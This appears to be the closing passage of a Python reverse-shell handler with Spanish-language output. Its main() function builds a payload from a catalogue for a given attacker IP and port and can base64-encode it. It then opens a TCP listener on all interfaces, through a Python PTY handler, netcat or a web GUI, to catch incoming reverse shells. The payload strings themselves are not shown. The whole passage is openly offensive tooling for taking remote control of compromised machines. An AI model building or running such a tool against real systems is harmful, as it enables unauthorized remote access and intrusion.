    args = parse_args()
    if args.no_color:
        for a in [x for x in vars(C) if not x.startswith("_")]:
            setattr(C, a, "")

    print(BANNER)
    validate_ip(args.ip)
    validate_port(args.port)
    auto_tty = not args.no_auto_tty
    rows, cols = get_terminal_size()

    print(f"{C.GREEN}[+] Dimensiones terminal: {rows}×{cols}{C.RESET}")
    print(f"{C.GREEN}[+] Modo TTY: {'auto (Python PTY)' if auto_tty else 'nc clásico'}{C.RESET}")

    if args.payload:
        if args.payload not in PAYLOAD_CATALOG:
            print(f"{C.RED}[!] Payload inválido. Válidos: {', '.join(PAYLOAD_CATALOG)}{C.RESET}"); sys.exit(1)
        key = args.payload
        raw = build_raw(key, args.ip, args.port)
    else:
        key, _ = interactive_selector(args.ip, args.port, args.encode)
        raw     = build_raw(key, args.ip, args.port)
    final = encode_payload(raw) if args.encode else raw
    display_payload(key, raw, final, args.encode)

    print(f"{C.CYAN}{C.BOLD}[i] Configuración:{C.RESET}")
    print(f"    IP          : {C.WHITE}{args.ip}{C.RESET}")
    print(f"    Puerto      : {C.WHITE}{args.port}{C.RESET}")
    print(f"    Payload     : {C.WHITE}{PAYLOAD_CATALOG[key][0]}{C.RESET}")
    print(f"    Base64      : {C.WHITE}{'Sí' if args.encode else 'No'}{C.RESET}")
    print(f"    Auto-TTY    : {C.WHITE}{'Sí' if auto_tty else 'No'}{C.RESET}")
    print(f"    GUI web     : {C.WHITE}{'Sí (puerto '+str(args.web_port)+')' if args.page_terminal else 'No'}{C.RESET}")
    print()

    if not auto_tty: show_tty_instructions(rows, cols)

    signal.signal(signal.SIGINT,  _global_signal)
    signal.signal(signal.SIGTERM, _global_signal)

    if args.page_terminal:
        state = {"ip": args.ip, "port": args.port,
                 "payload_key": key, "encode": args.encode}
        launch_web_gui(args.web_port, state)

        def _run_rev_listener():
            _rev_session.start_listener(args.port, rows, cols)

        threading.Thread(target=_run_rev_listener, daemon=True,
                         name="rev-shell-listener").start()
        print(f"{C.GREEN}[+] Listener TCP en 0.0.0.0:{args.port} (esperando reverse shell...){C.RESET}")
        print(f"{C.YELLOW}[*] Servidor activo. Ctrl+C para salir.{C.RESET}")
        try:
            _shutdown_event.wait()
        except KeyboardInterrupt:
            _global_signal(signal.SIGINT, None)
        return

    try: countdown(3, "[*] Lanzando listener en")
    except KeyboardInterrupt: _global_signal(signal.SIGINT, None)

    if auto_tty:
        launch_listener_auto(args.port, rows, cols)
    else:
        nc_path = check_dep("nc")
        launch_listener_nc(args.port, nc_path)

if __name__ == "__main__":
    main()
